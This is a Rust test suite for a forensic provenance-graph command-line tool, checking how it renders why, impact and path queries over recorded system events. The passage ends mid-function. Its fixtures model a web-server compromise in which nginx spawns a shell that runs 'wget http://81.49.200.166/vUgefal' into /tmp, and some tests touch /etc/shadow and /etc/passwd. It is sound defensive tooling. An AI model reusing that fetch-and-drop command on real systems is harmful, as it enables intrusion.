mod common;
use aetia_cli::cli::BudgetArgs;
use aetia_cli::render::text::describe_node;
use aetia_cli::{run_closure_query, run_path_query, ExitCode, Format, QueryKind};
use common::snapshot;

fn no_budgets() -> BudgetArgs {
    BudgetArgs {
        max_nodes: None,
        max_edges: None,
        max_depth: None,
    }
}

#[test]
fn why_renders_the_chain_with_evidence_on_every_edge() {
    let (out, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();

    assert!(out.contains("81.49.200.166"), "{out}");
    assert!(out.contains("nginx"), "{out}");
    assert!(out.contains("wget"), "{out}");
    assert!(out.contains("/tmp/vUgefal"), "{out}");
    assert!(out.contains("[root]"), "{out}");
    assert!(out.contains("[target]"), "{out}");
    assert!(
        out.contains("rec#18402119") || out.contains("rec#18_402_119"),
        "{out}"
    );
    assert!(out.contains("complete: true"), "{out}");
}

#[test]
fn the_observation_time_is_echoed_in_the_header() {
    let (out, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();
    // t=4000ns after the epoch, formatted at nanosecond precision.
    assert!(out.contains("at 1970-01-01T00:00:00.000004000Z"), "{out}");
    assert!(out.contains("1 match"), "{out}");
}

#[test]
fn a_recreated_path_reports_both_matches_separately() {
    let (out, _) = run_closure_query(
        &snapshot("recreated-path"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();
    assert!(out.contains("2 matches"), "{out}");
}

#[test]
fn parallel_edges_collapse_in_display_while_the_count_stays_honest() {
    let (out, _) = run_closure_query(
        &snapshot("read-storm"),
        QueryKind::Why,
        "pid:700",
        None,
        None,
        None,
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();

    assert!(
        out.contains("Read x40000") || out.contains("Read ×40000"),
        "{out}"
    );
    assert!(
        out.contains("edges: 40000"),
        "the underlying count is never hidden:\n{out}"
    );
}

#[test]
fn a_truncated_frontier_is_labelled_as_such_not_as_a_root() {
    let budgets = BudgetArgs {
        max_nodes: None,
        max_edges: None,
        max_depth: Some(2),
    };
    let (out, code) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        budgets,
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();

    assert!(out.contains("[truncated frontier]"), "{out}");
    assert!(out.contains("complete: false"), "{out}");
    assert!(out.contains("truncation: max-depth"), "{out}");
    assert_eq!(
        code.code(),
        0,
        "truncation alone is a real answer, not a failure"
    );
}

#[test]
fn an_explicit_observation_time_excludes_the_false_dependency() {
    let (out, _) = run_closure_query(
        &snapshot("false-dependency"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        Some("4000"),
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();
    assert!(
        !out.contains("/etc/shadow"),
        "the later read must not appear:\n{out}"
    );
}

#[test]
fn impact_renders_forward_from_the_entry_point() {
    let (out, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Impact,
        "pid:4721",
        None,
        None,
        Some("0"),
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();
    assert!(out.contains("/tmp/vUgefal"), "{out}");
}

#[test]
fn path_renders_the_route_between_two_selectors() {
    let (out, code) = run_path_query(
        &snapshot("wget-drop"),
        "pid:4721",
        "/tmp/vUgefal",
        None,
        "0",
        Format::Text,
        false,
        false,
    )
    .unwrap();
    assert!(out.contains("hops: 3"), "{out}");
    assert!(out.contains("nginx"), "{out}");
    assert_eq!(code.code(), 0);
}

/// An absence found under `--host` is an absence on that host only.
#[test]
fn no_route_says_which_host_was_searched() {
    let run = |host, format| {
        run_path_query(
            &snapshot("two-hosts"),
            "/tmp/alpha-only",
            "/etc/passwd",
            host,
            "0",
            format,
            false,
            false,
        )
        .unwrap()
        .0
    };
    let said = "no path from /tmp/alpha-only to /etc/passwd on host alpha at or after ";
    let text = run(Some("alpha"), Format::Text);
    assert!(text.starts_with(said), "{text}");
    let dot = run(Some("alpha"), Format::Dot);
    assert!(dot.contains(&format!("label=\"{said}")), "{dot}");

    let plain = "no path from /tmp/alpha-only to /etc/passwd at or after ";
    let text = run(None, Format::Text);
    assert!(text.starts_with(plain), "{text}");
    let dot = run(None, Format::Dot);
    assert!(dot.contains(&format!("label=\"{plain}")), "{dot}");
}

#[test]
fn an_unreachable_path_says_so_and_is_not_an_error() {
    let (out, code) = run_path_query(
        &snapshot("wget-drop"),
        "/tmp/vUgefal",
        "pid:4721",
        None,
        "0",
        Format::Text,
        false,
        false,
    )
    .unwrap();
    assert!(out.contains("no path"), "{out}");
    assert_eq!(code.code(), 0);
}

#[test]
fn a_selector_matching_nothing_exits_with_code_two() {
    let err = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/nonexistent",
        None,
        None,
        None,
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap_err();
    assert_eq!(err.exit_code().code(), 2);
}

/// `ancestors` and `descendants` return an UNCLASSIFIED closure: both `roots`
/// and `truncated_at` are empty by construction. Starting the tree at the
/// target instead collapses the whole explanation to one line, because the
/// target is a sink of the rendered edge set and has no outgoing edges in it.
/// The renderer must fall back to the structural roots of what it is drawing.
#[test]
fn ancestors_renders_the_whole_chain_not_just_the_target() {
    let (out, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Ancestors,
        "/tmp/vUgefal",
        None,
        None,
        None,
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();

    assert!(out.contains("81.49.200.166:80"), "{out}");
    assert!(out.contains("Process 4721"), "{out}");
    assert!(out.contains("Process 4988"), "{out}");
    assert!(out.contains("Process 4991"), "{out}");
    assert!(out.contains("File /tmp/vUgefal"), "{out}");
    assert!(out.contains("nodes: 5"), "{out}");
}

/// `impact` is a FORWARD closure, so its `roots` are the sinks where influence
/// stopped. Walking src -> dst from a sink renders nothing, collapsing the
/// tree to a single node. The brief's impact test above passes on the one line
/// that happens to render; this one pins the whole downstream chain.
#[test]
fn impact_renders_every_node_it_influenced_not_only_the_sink() {
    let (out, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Impact,
        "pid:4721",
        None,
        None,
        Some("0"),
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();

    assert!(out.contains("Process 4721"), "{out}");
    assert!(
        out.contains("Process 4988"),
        "the shell is downstream:\n{out}"
    );
    assert!(out.contains("Process 4991"), "wget is downstream:\n{out}");
    assert!(out.contains("File /tmp/vUgefal"), "{out}");
    assert!(out.contains("nodes: 4"), "{out}");
}

// ---- review round 3 ------------------------------------------------------

use aetia_graph::GraphBuilder;
use aetia_model::Fidelity;
use aetia_model::{EdgeKind, EntityId, EntityRef, Event, NodeAttrs, NodeId, NodeKind, Timestamp};

fn proc_ref(id: u128, pid: u32) -> EntityRef {
    let mut r = EntityRef::new(EntityId(id), NodeKind::Process);
    r.attrs = NodeAttrs {
        pid: Some(pid),
        cmdline: Some(format!("proc{id}")),
        ..NodeAttrs::default()
    };
    r
}

fn file_ref(id: u128, path: &str) -> EntityRef {
    let mut r = EntityRef::new(EntityId(id), NodeKind::File);
    r.attrs = NodeAttrs {
        path: Some(path.to_string()),
        ..NodeAttrs::default()
    };
    r
}

fn push(b: &mut GraphBuilder, ts: i64, kind: EdgeKind, src: EntityRef, dst: EntityRef) {
    b.push(Event {
        ts: Timestamp(ts),
        kind,
        src,
        dst,
        source_offset: ts as u64,
    });
}

/// Write a one-off graph beside the shared fixtures; each test uses its own name.
fn custom(name: &str, build: impl FnOnce(&mut GraphBuilder)) -> std::path::PathBuf {
    let dir = std::env::temp_dir().join("aetia-cli-text-custom");
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join(format!("{name}.aetia"));
    let mut b = GraphBuilder::new("test", name);
    build(&mut b);
    b.freeze(Fidelity::unqualified())
        .write_snapshot(&path)
        .unwrap();
    path
}

fn indent(line: &str) -> usize {
    line.len() - line.trim_start().len()
}

fn line_of<'a>(out: &'a str, needle: &str) -> (usize, &'a str) {
    out.lines()
        .enumerate()
        .find(|(_, l)| l.contains(needle))
        .unwrap_or_else(|| panic!("no line containing {needle:?}:\n{out}"))
}

/// Finding 1: p <-> f with f -> T. Every node is both a source and a
/// destination, so there is no structural root and the old fallback drew only
/// the target while the footer said `nodes: 3`.
#[test]
fn a_cycle_upstream_of_the_target_is_not_silently_dropped() {
    let snap = custom("cycle-upstream", |b| {
        let p = || proc_ref(1, 10);
        let f = || file_ref(2, "/var/cache/state");
        let t = || proc_ref(3, 30);
        push(b, 1_000, EdgeKind::Write, p(), f());
        push(b, 2_000, EdgeKind::Read, f(), p());
        push(b, 3_000, EdgeKind::Write, p(), f());
        push(b, 4_000, EdgeKind::Read, f(), t());
    });
    let (out, _) = run_closure_query(
        &snap,
        QueryKind::Why,
        "pid:30",
        None,
        None,
        None,
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();

    assert!(out.contains("nodes: 3"), "{out}");
    assert!(
        out.contains("Process 10"),
        "the cycle member must render:\n{out}"
    );
    assert!(out.contains("File /var/cache/state"), "{out}");
    assert!(out.contains("unreachable from any start node"), "{out}");
}

/// Finding 2: structure, not substrings. Each hop of the chain is on a later
/// line and indented strictly deeper than the one before.
#[test]
fn the_tree_nests_each_hop_deeper_than_its_parent() {
    let (out, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();

    let chain = [
        "NetworkEndpoint 81.49.200.166:80",
        "Process 4721",
        "Process 4988",
        "Process 4991",
        "File /tmp/vUgefal",
    ];
    let mut prev: Option<(usize, usize)> = None;
    for needle in chain {
        let (n, line) = line_of(&out, needle);
        let cur = (n, indent(line));
        if let Some(p) = prev {
            assert!(cur.0 > p.0, "{needle} must come after its parent:\n{out}");
            assert!(cur.1 > p.1, "{needle} must be indented deeper:\n{out}");
        }
        prev = Some(cur);
    }
    assert_eq!(indent(line_of(&out, "NetworkEndpoint").1), 0, "{out}");
}

/// Finding 3: `--at` genuinely changes the answer when it differs from the
/// default (wget's last activity, t=4000).
#[test]
fn an_explicit_at_that_differs_from_the_default_changes_the_result() {
    let run = |at: Option<&str>| {
        run_closure_query(
            &snapshot("wget-drop"),
            QueryKind::Why,
            "pid:4991",
            None,
            None,
            at,
            no_budgets(),
            Format::Text,
            false,
            false,
            false,
        )
        .unwrap()
        .0
    };
    let default = run(None);
    let early = run(Some("2500"));
    let exact = run(Some("3000"));

    assert!(default.contains("Process 4988"), "{default}");
    assert!(exact.contains("Process 4988"), "{exact}");
    assert!(
        !early.contains("Process 4988"),
        "the spawn at t=3000 is after t=2500:\n{early}"
    );
    assert!(
        early.contains("at 1970-01-01T00:00:00.000002500Z"),
        "{early}"
    );
    assert_ne!(default, early);
}

/// Finding 3: for a forward query `--at` replaces the first-activity default
/// (t=1000); at 2500 the spawn at t=2000 is already behind us.
#[test]
fn an_explicit_at_that_differs_from_the_default_changes_impact_too() {
    let (late, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Impact,
        "pid:4721",
        None,
        None,
        Some("2500"),
        no_budgets(),
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();
    assert!(!late.contains("Process 4988"), "{late}");
    assert!(late.contains("nodes: 1"), "{late}");
}

/// Finding 3: `--node` narrows an ambiguous selector to exactly one match.
#[test]
fn node_narrows_an_ambiguous_selector_to_one_target() {
    let run = |node: u32| {
        run_closure_query(
            &snapshot("recreated-path"),
            QueryKind::Why,
            "/tmp/vUgefal",
            Some(node),
            None,
            None,
            no_budgets(),
            Format::Text,
            false,
            false,
            false,
        )
        .unwrap()
        .0
    };
    // Nodes are numbered in order of first appearance: wget 0, first file 1,
    // second file 2.
    let first = run(1);
    let second = run(2);
    assert!(
        first.contains("rec#2") && !first.contains("rec#4"),
        "{first}"
    );
    assert!(
        second.contains("rec#4") && !second.contains("rec#2"),
        "{second}"
    );
}

/// Finding 5: `from` matches two processes sharing a pid. The lower-id one
/// reaches the target in two hops, the other in one. The old first-hit loop
/// answered with the two-hop route.
#[test]
fn path_picks_the_fewest_hops_across_every_resolved_pair() {
    let snap = custom("path-ambiguous", |b| {
        let a = || proc_ref(1, 77);
        let mid = || proc_ref(2, 78);
        let a2 = || proc_ref(3, 77);
        let t = || file_ref(4, "/tmp/target");
        push(b, 1_000, EdgeKind::Spawn, a(), mid());
        push(b, 2_000, EdgeKind::Write, mid(), t());
        push(b, 3_000, EdgeKind::Write, a2(), t());
    });
    let (out, _) = run_path_query(
        &snap,
        "pid:77",
        "/tmp/target",
        None,
        "0",
        Format::Text,
        false,
        false,
    )
    .unwrap();
    assert!(out.contains("hops: 1"), "{out}");
    assert!(out.contains("resolved: node#3 -> node#2"), "{out}");
}

/// Finding 5: the ambiguous `recreated-path` selector. Both files are one hop
/// away; the tie breaks on node id and the header says which was answered.
#[test]
fn path_over_a_recreated_path_echoes_the_endpoints_it_chose() {
    let run = |after: &str| {
        run_path_query(
            &snapshot("recreated-path"),
            "pid:4991",
            "/tmp/vUgefal",
            None,
            after,
            Format::Text,
            false,
            false,
        )
        .unwrap()
        .0
    };
    let both = run("0");
    assert!(both.contains("hops: 1"), "{both}");
    assert!(both.contains("resolved: node#0 -> node#1"), "{both}");
    // After t=2500 only the re-created file is reachable.
    let later = run("2500");
    assert!(later.contains("resolved: node#0 -> node#2"), "{later}");
}

/// Fix 3: `path` resolved two entities for one selector and answered for one
/// of them, saying only which node it chose. The closure queries print an
/// "N matches" line; this one said nothing, so a reader had no reason to
/// reach for `node:<id>`.
#[test]
fn path_text_reports_how_many_entities_each_selector_matched() {
    let (out, _) = run_path_query(
        &snapshot("recreated-path"),
        "pid:4991",
        "/tmp/vUgefal",
        None,
        "0",
        Format::Text,
        false,
        false,
    )
    .unwrap();
    assert!(out.contains("from: 1 match"), "{out}");
    assert!(out.contains("to: 2 matches"), "{out}");
    assert!(
        out.contains("after: 1970-01-01T00:00:00.000000000Z"),
        "the anchor is always echoed: {out}"
    );
}

/// And on the branch with no route to report, where there is nothing else to
/// tell the reader their selector was ambiguous.
#[test]
fn a_missing_route_still_reports_the_match_counts() {
    let (out, _) = run_path_query(
        &snapshot("recreated-path"),
        "/tmp/vUgefal",
        "pid:4991",
        None,
        "0",
        Format::Text,
        false,
        false,
    )
    .unwrap();
    assert!(out.contains("no path"), "{out}");
    assert!(out.contains("from: 2 matches"), "{out}");
    assert!(out.contains("to: 1 match"), "{out}");
}

// ---- path completeness ---------------------------------------------------

/// Write a prebuilt graph beside the shared fixtures. The `path_severed_*`
/// fixtures are not in `aetia_fixtures::all()`, so `snapshot(name)` cannot
/// reach them.
fn write_fixture(name: &str, graph: aetia_graph::Graph) -> std::path::PathBuf {
    let dir = std::env::temp_dir().join("aetia-cli-text-custom");
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join(format!("{name}.aetia"));
    graph.write_snapshot(&path).unwrap();
    path
}

#[test]
fn an_incomplete_path_exits_three_only_when_asked() {
    let g = write_fixture(
        "path-severed-frontier",
        aetia_fixtures::path_severed_frontier(),
    );

    let (_, code) = run_path_query(
        &g,
        "pid:100",
        "path:/tmp/island",
        None,
        "0",
        Format::Text,
        false,
        false,
    )
    .expect("query");
    assert_eq!(code, ExitCode::Ok, "a negative is not an error");

    let (_, code) = run_path_query(
        &g,
        "pid:100",
        "path:/tmp/island",
        None,
        "0",
        Format::Text,
        true,
        false,
    )
    .expect("query");
    assert_eq!(
        code,
        ExitCode::Incomplete,
        "--fail-on-truncated and not complete"
    );
}

#[test]
fn a_complete_path_exits_zero_even_with_the_flag() {
    let g = write_fixture("false-dependency", aetia_fixtures::false_dependency());
    let (_, code) = run_path_query(
        &g,
        "path:/etc/shadow",
        "path:/tmp/vUgefal",
        None,
        "0",
        Format::Text,
        true,
        false,
    )
    .expect("query");
    assert_eq!(code, ExitCode::Ok, "a proven absence is complete");
}

/// `path:/tmp/s` resolves to two File nodes; the lower-id one is severed
/// outbound and reaches nothing, the higher-id one has a route. Pairs are
/// searched in node-id order, so the incomplete pair comes FIRST and the
/// complete, route-bearing pair LAST: the aggregate must stay incomplete.
#[test]
fn one_incomplete_pair_makes_the_aggregate_incomplete() {
    use aetia_model::{Attribution, Severed};
    let g = custom("path-two-pairs", |b| {
        push(
            b,
            5_000,
            EdgeKind::Read,
            file_ref(1, "/tmp/s"),
            proc_ref(2, 50),
        );
        push(
            b,
            1_000,
            EdgeKind::Read,
            file_ref(3, "/tmp/s"),
            proc_ref(4, 9),
        );
        b.note_drop(
            &[Attribution {
                entity: EntityId(1),
                severed: Severed::Outbound,
            }],
            "outbound edges of the first /tmp/s were dropped",
        );
    });
    let (out, code) = run_path_query(
        &g,
        "path:/tmp/s",
        "pid:9",
        None,
        "0",
        Format::Text,
        true,
        false,
    )
    .expect("query");
    assert!(
        out.contains("hops: 1"),
        "the later pair found a route: {out}"
    );
    assert_eq!(code, ExitCode::Incomplete, "the earlier pair was severed");
}

/// The shallow-severance route must say so in text; the whole output is pinned
/// below, this is the quick probe.
#[test]
fn an_incomplete_path_says_so_in_text() {
    let g = write_fixture(
        "path-severed-shallow",
        aetia_fixtures::path_severed_shallow(),
    );
    let (out, _) = run_path_query(
        &g,
        "pid:100",
        "pid:101",
        None,
        "0",
        Format::Text,
        false,
        false,
    )
    .expect("query");
    assert!(out.contains("complete: false"), "{out}");
}

// ---- whole-text path output ----------------------------------------------
//
// Every assertion below compares the COMPLETE output, line by line, so line
// order and inner spacing are pinned. A `contains` probe pins neither, which is
// how a mis-rendered line once lived for a whole branch.

fn path_text(name: &str, g: aetia_graph::Graph, from: &str, to: &str) -> String {
    let p = write_fixture(name, g);
    let (out, code) =
        run_path_query(&p, from, to, None, "0", Format::Text, false, false).expect("query");
    assert_eq!(code, ExitCode::Ok);
    out
}

fn lines(ls: &[&str]) -> String {
    let mut s = ls.join("\n");
    s.push('\n');
    s
}

#[test]
fn the_whole_incomplete_negative_is_pinned_byte_for_byte() {
    let out = path_text(
        "wt-negative-incomplete",
        aetia_fixtures::path_severed_frontier(),
        "pid:100",
        "path:/tmp/island",
    );
    assert_eq!(
        out,
        lines(&[
            "no path from pid:100 to path:/tmp/island at or after 1970-01-01T00:00:00.000000000Z",
            "from: 1 match   to: 1 match",
            "complete: false   1 expanded node had outbound edges missing from this graph, so this absence is unproven",
            "  severed: File /tmp/mid (the onward edges of /tmp/mid were dropped)",
            "verified: no (section checksums were NOT checked; pass --verify to check them)",
        ]),
        "the statement is one line: the sentence is not broken mid-way"
    );
}

/// The flagship case: a proven absence. It AFFIRMS its completeness rather
/// than leaving the reader to infer it from the absence of a warning, which is
/// the inference this whole concept exists to abolish. An earlier shape printed
/// nothing here and was byte-identical to a pre-branch binary's output; that
/// was a choice this test pinned, never a requirement of the spec.
#[test]
fn the_whole_complete_negative_is_pinned_byte_for_byte() {
    let out = path_text(
        "wt-negative-complete",
        aetia_fixtures::false_dependency(),
        "path:/etc/shadow",
        "path:/tmp/vUgefal",
    );
    assert_eq!(
        out,
        lines(&[
            "no path from path:/etc/shadow to path:/tmp/vUgefal at or after 1970-01-01T00:00:00.000000000Z",
            "from: 1 match   to: 1 match",
            "complete: true   no expanded node had outbound edges missing from this graph, so this absence is proven; a drop that named nothing marks no node and is not counted here",
            "verified: no (section checksums were NOT checked; pass --verify to check them)",
        ]),
        "a proven absence says so, and never by saying nothing"
    );
}

/// C2: the pair that returns the route is itself incomplete. This is the case
/// the spec's section 2 cares most about on the positive side: a route found,
/// with a shorter one possibly hidden.
#[test]
fn the_whole_incomplete_route_is_pinned_byte_for_byte() {
    let out = path_text(
        "wt-route-incomplete",
        aetia_fixtures::path_severed_shallow(),
        "pid:100",
        "pid:101",
    );
    assert_eq!(
        out,
        lines(&[
            "path   hops: 2   from 1970-01-01T00:00:00.000001000Z to 1970-01-01T00:00:00.000002000Z",
            "after: 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match",
            "resolved: node#0 -> node#2",
            "complete: false   1 expanded node had outbound edges missing from this graph, so a shorter route may exist that this graph cannot show",
            "  severed: Process 100 start (an outbound edge of the start process was dropped)",
            "verified: no (section checksums were NOT checked; pass --verify to check them)",
            "",
            "Process 100 start",
            "+- Write  00:00:00.000  rec#1",
            "   File /tmp/mid",
            "   +- Read  00:00:00.000  rec#2",
            "      Process 101 end",
        ])
    );
}

#[test]
fn the_whole_complete_route_is_pinned_byte_for_byte() {
    let out = path_text(
        "wt-route-complete",
        aetia_fixtures::wget_drop(),
        "pid:4721",
        "path:/tmp/vUgefal",
    );
    assert_eq!(
        out,
        lines(&[
            "path   hops: 3   from 1970-01-01T00:00:00.000002000Z to 1970-01-01T00:00:00.000004000Z",
            "after: 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match",
            "resolved: node#1 -> node#4",
            "complete: true   no expanded node had outbound edges missing from this graph, so no shorter route is hidden; a drop that named nothing marks no node and is not counted here",
            "verified: no (section checksums were NOT checked; pass --verify to check them)",
            "",
            "Process 4721 nginx: worker process",
            "+- Spawn  00:00:00.000  rec#18419006",
            "   Process 4988 /bin/sh -c wget http://81.49.200.166/vUgefal",
            "   +- Spawn  00:00:00.000  rec#18419112",
            "      Process 4991 wget http://81.49.200.166/vUgefal",
            "      +- Write  00:00:00.000  rec#18429372",
            "         File /tmp/vUgefal",
        ])
    );
}

/// The count phrase is the one piece of grammar in the block: `1 node had`,
/// `2 nodes had`. Both severed nodes are listed, in ascending node-id order.
#[test]
fn two_severed_nodes_are_counted_in_the_plural_and_listed_in_order() {
    let out = path_text(
        "wt-plural",
        aetia_fixtures::path_severed_ordered(),
        "pid:100",
        "pid:101",
    );
    assert_eq!(
        out,
        lines(&[
            "path   hops: 2   from 1970-01-01T00:00:00.000001000Z to 1970-01-01T00:00:00.000003000Z",
            "after: 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match",
            "resolved: node#2 -> node#3",
            "complete: false   2 expanded nodes had outbound edges missing from this graph, so a shorter route may exist that this graph cannot show",
            "  severed: Process 102 mid (the outbound edges of both start and mid were dropped)",
            "  severed: Process 100 start (the outbound edges of both start and mid were dropped)",
            "verified: no (section checksums were NOT checked; pass --verify to check them)",
            "",
            "Process 100 start",
            "+- Spawn  00:00:00.000  rec#2",
            "   Process 102 mid",
            "   +- Spawn  00:00:00.000  rec#3",
            "      Process 101 end",
        ])
    );
}

/// Each severed node carries ITS OWN drop reason, not the first severed node's
/// reason repeated. Nothing else in the suite could tell those apart: every
/// other fixture severs one node, or severs two through a single `note_drop`
/// so both read the same string. Appendix A tells an operator to read that
/// reason to tell an expected gap from real damage, so a broadcast reason
/// sends the investigation at the wrong telemetry record and the output still
/// looks right.
#[test]
fn each_severed_node_reports_its_own_drop_reason_in_text() {
    let out = path_text(
        "wt-two-reasons",
        aetia_fixtures::path_severed_two_reasons(),
        "pid:100",
        "pid:101",
    );
    assert_eq!(
        out,
        lines(&[
            "path   hops: 2   from 1970-01-01T00:00:00.000001000Z to 1970-01-01T00:00:00.000002000Z",
            "after: 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match",
            "resolved: node#0 -> node#2",
            "complete: false   2 expanded nodes had outbound edges missing from this graph, so a shorter route may exist that this graph cannot show",
            "  severed: Process 100 start (an exec by the start process was never recorded)",
            "  severed: Process 102 mid (a write by the mid process named a file no record defines)",
            "verified: no (section checksums were NOT checked; pass --verify to check them)",
            "",
            "Process 100 start",
            "+- Spawn  00:00:00.000  rec#1",
            "   Process 102 mid",
            "   +- Spawn  00:00:00.000  rec#2",
            "      Process 101 end",
        ]),
        "two reasons, each beside the node it belongs to"
    );
}

/// `describe_node`'s `Group` arm. The gid is the node's only attribute, so the
/// label is the one place an operator reads it in the text and dot renderers,
/// and an absent gid reads `(unknown)`, never `0`: gid 0 is root's group and a
/// real value.
#[test]
fn a_group_node_is_described_by_its_gid_and_an_absent_gid_is_unknown_not_zero() {
    let mut b = GraphBuilder::new("test", "0.1.0");
    let mut g1000 = EntityRef::new(EntityId(1), NodeKind::Group);
    g1000.attrs.gid = Some(1000);
    let mut g0 = EntityRef::new(EntityId(2), NodeKind::Group);
    g0.attrs.gid = Some(0);
    let gnone = EntityRef::new(EntityId(3), NodeKind::Group);
    let mut p = EntityRef::new(EntityId(4), NodeKind::Process);
    p.attrs.pid = Some(7);
    for (i, g) in [g1000, g0, gnone].into_iter().enumerate() {
        b.push(Event {
            ts: Timestamp(1 + i as i64),
            kind: EdgeKind::RunsAsGroup,
            src: g,
            dst: p.clone(),
            source_offset: i as u64,
        });
    }
    let g = b.freeze(Fidelity::unqualified());

    let label = |entity: u128| {
        let id = (0..g.counts().nodes as u32)
            .map(NodeId)
            .find(|id| g.node(*id).entity() == EntityId(entity))
            .expect("node present");
        describe_node(&g, id, None)
    };
    assert_eq!(label(1), "Group 1000");
    assert_eq!(label(2), "Group 0", "root's group is a value, not absence");
    assert_eq!(label(3), "Group (unknown)");
}

fn two_hosts(selector: &str, host: Option<&str>, format: Format) -> String {
    let b = BudgetArgs {
        max_nodes: None,
        max_edges: None,
        max_depth: None,
    };
    let path = snapshot("two-hosts");
    let kind = QueryKind::Impact;
    run_closure_query(
        &path, kind, selector, None, host, None, b, format, false, false, false,
    )
    .expect("answers")
    .0
}

#[test]
fn an_answer_says_its_host_when_the_snapshot_holds_several() {
    let out = two_hosts("/etc/passwd", None, Format::Text);
    let heads: Vec<&str> = out.lines().filter(|l| l.starts_with("impact")).collect();
    let head = |e: &str, host: &str, at: &str| {
        format!(
            "impact /etc/passwd   (2 matches: {e:0>32}, on {host}, at 1970-01-01T00:00:00.{at}Z)"
        )
    };
    assert_eq!(
        heads,
        [
            head("21", "alpha", "000001000"),
            head("24", "beta", "000003000")
        ]
    );
    assert_eq!(
        out.matches("alpha").count(),
        2,
        "the head and the file's own name:\n{out}"
    );

    let out = two_hosts("/etc/passwd", Some("beta"), Format::Text);
    assert!(out.contains("(1 match: "), "{out}");
    assert!(!out.contains("alpha"), "{out}");
}

#[test]
fn a_node_on_another_host_than_the_answer_says_so() {
    use aetia_model::{EdgeKind, EntityId, EntityRef, Event, Fidelity, NodeKind, Timestamp};
    // No log seen so far joins two hosts. The renderer does not assume that.
    let mut b = aetia_fixtures::two_hosts_builder();
    let end = |id| EntityRef::new(EntityId(id), NodeKind::Process);
    for (n, src, dst) in [(1, 0x23, end(0x25)), (2, 0x23, end(0x30))] {
        b.push(Event {
            ts: Timestamp(4_000 + n),
            kind: EdgeKind::Read,
            src: EntityRef::new(EntityId(src), NodeKind::File),
            dst,
            source_offset: 10,
        });
    }
    let g = b.freeze(Fidelity::unqualified());
    let from = g.node_by_entity(EntityId(0x23)).unwrap();
    let budgets = aetia_query::Budgets {
        max_nodes: None,
        max_edges: None,
        max_depth: None,
    };
    let sg = aetia_query::descendants(&g, from, Timestamp(0), budgets);
    let kind = QueryKind::Descendants;
    let out = aetia_cli::render::text::render_text_subgraph(&g, &sg, kind, "/tmp/alpha-only", 1);
    assert!(out.contains("Process 100 cat /etc/passwd on beta"), "{out}");
    assert!(out.contains("Process ? (unknown) on unknown host"), "{out}");
}

#[test]
fn a_route_says_the_host_of_both_its_ends() {
    let run = |host| {
        let path = snapshot("two-hosts");
        let (from, to) = ("/etc/passwd", "/tmp/alpha-only");
        run_path_query(&path, from, to, host, "0", Format::Text, false, false)
            .unwrap()
            .0
    };
    for host in [None, Some("alpha")] {
        let out = run(host);
        let line = out
            .lines()
            .find(|l| l.starts_with("resolved:"))
            .expect("a route");
        assert_eq!(
            line, "resolved: node#0 on alpha -> node#2 on alpha",
            "{out}"
        );
        assert!(!out.contains("beta"), "{out}");
    }
}

#[test]
fn a_picture_says_the_host_of_each_node() {
    let out = two_hosts("/etc/passwd", Some("beta"), Format::Dot);
    assert!(
        out.contains(r#"[label="File /etc/passwd\non beta""#),
        "{out}"
    );
    assert!(
        out.contains(r#"[label="Process 100 cat /etc/passwd\non beta""#),
        "{out}"
    );
}

/// `two_hosts` with one more record read from `src` by `dst`.
fn read_on(b: &mut aetia_graph::GraphBuilder, ts: i64, src: u128, dst: aetia_model::EntityRef) {
    use aetia_model::{EdgeKind, EntityId, EntityRef, Event, NodeKind, Timestamp};
    b.push(Event {
        ts: Timestamp(ts),
        kind: EdgeKind::Read,
        src: EntityRef::new(EntityId(src), NodeKind::File),
        dst,
        source_offset: 10,
    });
}

/// The route between two entities, as `path` prints it.
fn route_text(g: &aetia_graph::Graph, from: u128, to: u128) -> String {
    use aetia_model::{EntityId, Timestamp};
    let node = |e| g.node_by_entity(EntityId(e)).unwrap();
    let q = aetia_cli::render::PathQuery {
        from: "from",
        to: "to",
        host: None,
        after: Timestamp(0),
        from_matches: 1,
        to_matches: 1,
    };
    let a = aetia_query::path(g, node(from), node(to), Timestamp(0));
    assert!(a.route.is_some(), "a route");
    aetia_cli::render::text::render_text_path(g, &q, &a)
}

#[test]
fn a_node_of_unknown_host_says_so_under_an_answer_of_unknown_host() {
    use aetia_model::{EntityId, EntityRef, Fidelity, NodeKind};
    let mut b = aetia_fixtures::two_hosts_builder();
    let mut middle = EntityRef::new(EntityId(0x31), NodeKind::Process);
    middle.attrs.pid = Some(7);
    read_on(&mut b, 4_000, 0x30, middle);
    read_on(
        &mut b,
        4_001,
        0x30,
